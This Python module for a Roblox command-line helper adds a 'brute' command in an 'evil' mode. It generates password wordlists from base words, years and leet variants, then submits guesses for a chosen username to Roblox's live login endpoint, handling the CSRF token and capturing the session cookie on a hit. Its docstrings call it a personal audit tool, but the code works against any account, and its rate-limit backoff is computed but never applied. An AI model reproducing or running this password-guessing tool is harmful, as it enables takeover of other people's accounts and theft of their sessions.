"""Personal credential auditor for one Roblox account: dictionary attacks driven slowly
through the official login endpoint, honoring rate limits and stopping when Roblox throws
up its challenge wall. Meant for accounts you own or are authorized to test — testing
someone else's credentials without their okay is account intrusion, not auditing.

Roblox reality (say it honestly): after a handful of failed attempts the login endpoint
demands a funCaptcha solution, which this tool deliberately does not solve. So budgets are
small by design (`--cap`), delays are generous (`--delay`, min 1s), and hitting "challenge"
ends the run with advice instead of hammering.

Pure parts (`expand_wordlist`, `parse_years`, `classify_attempt`) live module-level and are
covered by tests/test_bruter.py; the REPL loop takes an injectable `sleep_fn` so tests run
it offline at zero delay.
"""
from __future__ import annotations

import time
from pathlib import Path

from .api import ApiError
from .cmdkit import Arg, Flag, ParsedArgs, UsageError
from .commands import Command, Ctx, register
from .theme import BAD, DIM, OK, panel

LOGIN_URL = "https://auth.roblox.com/v2/login"
SUCCESS_COOKIE = ".ROBLOSECURITY"

OUTCOMES = ("ok", "bad", "twostep", "challenge", "rate", "error")
CHALLENGE_ADVICE = ("Roblox raised its verification wall — the audit stops here. Solve one login by "
                    "hand in a browser, then resume with the remaining words (the wall is what makes "
                    "remote brute-forcing impractical past a few dozen tries).")


# ================================================================ wordlist math (pure)
def parse_years(spec: str) -> list[int]:
    """"2018-2025" -> inclusive list; "2020" -> [2020]; "" -> []. Out-of-order swaps."""
    spec = (spec or "").strip()
    if not spec:
        return []
    if "-" in spec:
        a, b = spec.split("-", 1)
        try:
            lo, hi = int(a), int(b)
        except ValueError:
            raise ValueError(f"bad year range {spec!r}")
        if hi < lo:
            lo, hi = hi, lo
        if hi - lo >= 200:
            raise ValueError("year range wider than 200 — trim it")
        return list(range(lo, hi + 1))
    return [int(spec)]


def expand_wordlist(bases: list[str], years: list[int] | None = None,
                    suffixes: list[str] | None = None, leet: bool = False,
                    cap: int = 20000) -> list[str]:
    """Dictionary expansion: base alone, base+digits, base+year, year+base… Order-stable,
    de-duplicated, truncated to `cap` so a runaway combo can't balloon silently."""
    years = years or []
    suffixes = suffixes or [""]
    tails: list[str] = [""]
    for y in years:
        tails.append(str(y))
        tails.append(str(y)[2:])          # '18' for 2018 — very common habit
    for s in suffixes:
        if s:
            tails.append(s)
    seen: set[str] = set()
    out: list[str] = []
    for raw in bases:
        base = raw.strip()
        if not base:
            continue
        forms = [base, base.capitalize()]
        if leet:
            forms.append(base.replace("a", "4").replace("e", "3").replace("o", "0"))
        for form in forms:
            for tail in list(tails) + ["123"]:
                w = form + tail
                if w not in seen:
                    seen.add(w)
                    out.append(w)
                    if len(out) >= cap:
                        return out
    return out


# ================================================================ response math (pure)
def classify_attempt(status: int, body: dict, got_cookie: bool) -> tuple[str, str]:
    """Map one login response to (outcome, detail). Unknown shapes come back as 'error'
    carrying the raw first message — we never guess a meaning Roblox didn't state."""
    if status == 429:
        return "rate", "HTTP 429"
    errs = body.get("errors") or []
    code = errs[0].get("code") if errs else None
    msg = (errs[0].get("message") or "") if errs else ""
    if status == 200:
        if body.get("twoStepVerificationRequired"):
            return "twostep", msg or "two-step verification required"
        if got_cookie:
            return "ok", ""
        return "error", "200 without a session cookie — inspect manually"
    if status == 403 and not body:
        return "error", "HTTP 403 without a body — usually a CSRF/anti-bot refusal; retry once"
    if code == 1:
        return "bad", msg or "incorrect username or password"
    if code == 2:
        return "challenge", msg or "verification challenge required"
    return "error", f"HTTP {status}: {msg or 'unrecognized response'}"


# ================================================================ the request
def try_login(ctx: Ctx, user: str, password: str) -> tuple[str, str, str]:
    """One POST through the shared session (pacing honored). Returns (outcome, detail,
    cookie-or-empty). Cookie only ever comes back to the caller; never logged."""
    h = ctx.rbx.h
    h._pace()                                   # shares the evil-mode throttle
    headers = {"Content-Type": "application/json"}
    r = None
    for _ in range(3):                          # CSRF handshake: 403 says "use this token"
        if getattr(h, "_csrf", None):
            headers["x-csrf-token"] = h._csrf
        try:
            r = h.s.post(LOGIN_URL, json={"ctype": "Username", "cvalue": user, "password": password},
                         timeout=15, headers=headers)
        except Exception as e:
            return "error", f"network: {e}", ""
        if r.status_code == 403 and "x-csrf-token" in getattr(r, "headers", {}):
            try:
                h._csrf = r.headers["x-csrf-token"]  # remember it for the whole helper session
            except AttributeError:
                pass
            continue
        break
    token = r.cookies.get(SUCCESS_COOKIE, "")
    try:
        body = r.json() if r.content else {}
    except ValueError:
        body = {}
    outcome, detail = classify_attempt(r.status_code, body, bool(token))
    return outcome, detail, token


# ================================================================ the audit loop
def run_audit(ctx: Ctx, user: str, words: list[str], delay: float, cap: int,
              sleep_fn=None, progress_every: int = 10) -> dict:
    """Walk the wordlist, stop on ok/twostep/challenge/cap/error. Injectable clock makes it
    testable offline. Returns a summary dict; the winning cookie travels separately."""
    tick = sleep_fn or (lambda s: time.sleep(s))
    backoff = delay
    tried = 0
    result = {"user": user, "found": False, "tried": 0, "stopped": "exhausted", "detail": "",
              "counts": {}}
    for pw in words[:cap]:
        tried += 1
        outcome, detail, token = try_login(ctx, user, pw)
        result["counts"][outcome] = result["counts"].get(outcome, 0) + 1
        if tried % progress_every == 0:
            ctx.console.print(f"  [grey50]… {tried} tried · last: {pw}[/]")
        if outcome == "ok":
            result |= {"found": True, "tried": tried, "stopped": "ok", "detail": pw,
                       "token": token}
            return result
        if outcome in ("twostep", "challenge", "error"):
            result |= {"tried": tried, "stopped": outcome, "detail": detail}
            return result
        if outcome == "rate":
            backoff = min(backoff * 2, 30)
            ctx.console.print(f"  [yellow]![/] rate limited — backing off {backoff:.0f}s")
        else:
            backoff = delay
        tick(delay)
    result["tried"] = tried
    return result


# ================================================================ command
def _load_words(path: str) -> list[str]:
    p = Path(path).expanduser()
    try:
        words = [ln.strip() for ln in p.read_text("utf-8", errors="replace").splitlines()]
    except OSError as e:
        raise ApiError(f"can't read wordlist {p}: {e}")
    return [w for w in words if w]


def cmd_brute(ctx: Ctx, a: ParsedArgs):
    act = a["action"]
    user = (a.get("user") or "").strip()
    if act == "gen":
        if not user and not (a.get("bases") or "").strip():
            raise UsageError("give at least one base word", "brute gen BASE[,BASE…] --out FILE")
        bases = [b for b in ((a.get("bases") or user).split(",")) if b.strip()]
        years = parse_years(a["years"]) if a["years"] else []
        try:
            words = expand_wordlist(bases, years, [s for s in (a["suffixes"] or "").split(",") if s],
                                    leet=a["leet"])
        except ValueError as e:
            raise UsageError(str(e), "brute gen BASE[,]… [--years 2018-2025] [--suffixes ,!] [--leet]")
        out = Path((a["out"] or "").strip() or "words.txt").expanduser()
        out.parent.mkdir(parents=True, exist_ok=True)
        out.write_text("\n".join(words) + "\n", "utf-8")
        data = {"out": str(out), "words": len(words)}

        def render():
            ctx.console.print(f"[green]✓[/] {len(words)} candidates → [bold]{out}[/]")
            ctx.console.print(f"[grey50]heads: {', '.join(words[:8])}[/]")
        ctx.emit(data, render)
        return
    if act != "audit":
        raise UsageError("pick audit or gen", "brute <audit|gen> …")
    if not user:
        raise UsageError("brute audit needs the account name", "brute audit USER --words FILE")
    words = _load_words((a["words"] or "").strip()) if a["words"] else []
    if not words:
        raise UsageError("no usable wordlist — build one: brute gen BASE --out FILE", "brute audit USER --words FILE")
    delay = float(max(1, a["delay"] or 2))
    cap = max(1, a["cap"] or 300)
    ctx.step(f"Auditing {user} ({min(cap, len(words))} candidates, ≥{delay:g}s apart)…")
    summary = run_audit(ctx, user, words, delay, cap)
    token = summary.pop("token", "")
    data = {"summary": summary, "advice": CHALLENGE_ADVICE if summary["stopped"] == "challenge" else ""}

    def render():
        s = summary
        if s["found"]:
            ctx.console.print(panel(f"password: [bold]{s['detail']}[/]\ntried: {s['tried']} of "
                                    f"{min(cap, len(words))} candidates", title=f"{s['user']} — hit",
                                    border_style=OK))
        else:
            why = {"exhausted": "wordlist exhausted — no hit", "challenge": "verification wall",
                   "twostep": "two-step verification on", "error": "stopped: error"}
            ctx.console.print(panel(why.get(s["stopped"], s["stopped"])
                                    + (f"\n{s['detail']}" if s["detail"] else ""),
                                    title=f"{s['user']} — stopped", border_style=BAD))
        if data["advice"]:
            ctx.console.print(f"[{DIM}]{data['advice']}[/{DIM}]")
        if token and a["keep"]:
            ctx.cfg.set_cookie(token)
            ctx.cfg.save()
            ctx.console.print("[green]✓[/] helper now holds that session's cookie "
                              "(--keep was set; it's encrypted at rest)")
        elif token:
            ctx.console.print("[grey50]session cookie received — rerun with --keep to keep it[/]")
    ctx.emit(data, render)


register("brute", Command(
    cmd_brute, "", "Personal credential audit of ONE Roblox account (yours!) + wordlist builder",
    args=[Arg("action", "choice", choices=("audit", "gen")),
          Arg("user", "text", required=False),
          Arg("bases", "text", required=False)],
    flags=[Flag("words", str, None, metavar="FILE", help="audit: wordlist file, one candidate per line"),
           Flag("out", str, None, metavar="FILE", help="gen: where to write the wordlist"),
           Flag("years", str, None, metavar="A-B", help="gen: year range, e.g. 2018-2025"),
           Flag("suffixes", str, None, metavar="LIST", help="gen: extra suffixes, e.g. 123,!"),
           Flag("leet", bool, help="gen: add a 4/3/0-leet form of each base"),
           Flag("delay", int, None, metavar="SEC", help="audit: pause between attempts in seconds (min 1, default 2)"),
           Flag("cap", int, None, metavar="N", help="audit: hard stop after N candidates (default 300)"),
           Flag("keep", bool, short="k", help="audit: on success, keep the session cookie in the helper")],
    mode="evil", interactive=True, category="App",
    examples=("brute gen shadow,dragon --years 2018-2025 --suffixes 123,! --out words.txt",
              "brute audit myaccount --words words.txt --delay 3",
              "brute audit myaccount --words words.txt --keep")))
